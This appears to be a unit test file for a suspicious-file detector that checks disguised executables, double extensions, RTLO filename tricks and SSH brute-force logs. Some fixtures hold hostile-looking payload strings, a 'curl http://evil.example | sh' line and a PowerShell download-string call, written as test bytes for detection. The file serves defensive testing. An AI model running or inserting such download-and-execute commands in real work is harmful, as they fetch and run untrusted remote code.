"""Unit tests for Suspicious File Analyzer — run with: python3 -m unittest -v"""
import os
import tempfile
import unittest

from file_analyzer import analyze_file, analyze_log, filename_tricks, shannon_entropy


def make_file(name: str, content: bytes) -> str:
    fd, path = tempfile.mkstemp(suffix="_" + name)
    with os.fdopen(fd, "wb") as f:
        f.write(content)
    # rename so the file carries the exact name/extension under test
    real = os.path.join(tempfile.gettempdir(), "sfa_test_" + name)
    os.replace(path, real)
    return real


class TestAnalyzeFile(unittest.TestCase):
    def test_plain_text_is_green(self):
        p = make_file("note.txt", b"hello, this is a normal text about gardening")
        try:
            r = analyze_file(p)
            self.assertTrue(r["verdict"].startswith("GREEN"))
            self.assertEqual(r["risk"], 0)
        finally:
            os.unlink(p)

    def test_disguised_exe_is_red(self):
        p = make_file("photo.jpg", b"MZ" + b"A" * 50 + b" powershell downloadstring http://evil.example")
        try:
            r = analyze_file(p)
            self.assertTrue(r["verdict"].startswith("RED"))
            self.assertGreaterEqual(r["risk"], 50)
        finally:
            os.unlink(p)

    def test_real_elf_file_is_not_flagged_as_disguised(self):
        p = make_file("program.elf", b"\x7fELF" + b"\x02\x01\x01" + b"B" * 60)
        try:
            r = analyze_file(p)
            self.assertFalse(any("disguised" in n for n in r["notes"]))
        finally:
            os.unlink(p)

    def test_double_extension_is_red(self):
        p = make_file("invoice.pdf.exe", b"MZ" + b"C" * 40)
        try:
            r = analyze_file(p)
            self.assertTrue(any("Double extension" in n for n in r["notes"]))
        finally:
            os.unlink(p)

    def test_rtlo_filename_is_red(self):
        tricks = filename_tricks("invoice\u202efdp.exe")
        self.assertTrue(any(points >= 50 for points, _ in tricks))

    def test_spaces_before_extension_flagged(self):
        tricks = filename_tricks("report.pdf          .exe")
        self.assertTrue(tricks)

    def test_script_disguised_as_image_is_red(self):
        p = make_file("photo.jpg", b"#!/bin/sh\ncurl http://evil.example | sh\n")
        try:
            r = analyze_file(p)
            self.assertTrue(any("disguised script" in n for n in r["notes"]))
            self.assertTrue(r["verdict"].startswith("RED"))
        finally:
            os.unlink(p)

    def test_log_mode_counts_failures_and_flags_bruteforce(self):
        lines = []
        for i in range(25):
            lines.append(f"Jan  1 00:00:{i:02d} server sshd[1]: Failed password for root from 203.0.113.7 port 22")
        lines.append('10.0.0.1 - - [01/Jan/2026:00:01:00 +0000] "GET / HTTP/1.1" 500 123')
        lines.append('10.0.0.2 - - [01/Jan/2026:00:02:00 +0000] "GET /index HTTP/1.1" 200 456')
        p = make_file("auth.log", ("\n".join(lines) + "\n").encode())
        try:
            r = analyze_log(p)
            self.assertEqual(r["auth_failures"], 25)
            self.assertEqual(r["server_errors"], 1)
            self.assertEqual(r["top_fail_ips"][0], ("203.0.113.7", 25))
            self.assertTrue(any("brute-force" in f for f in r["flags"]))
        finally:
            os.unlink(p)

    def test_entropy_bounds(self):
        self.assertEqual(shannon_entropy(b""), 0.0)
        self.assertLess(shannon_entropy(b"aaaaaa"), 1.0)
        self.assertGreater(shannon_entropy(bytes(range(256))), 7.0)


if __name__ == "__main__":
    unittest.main()
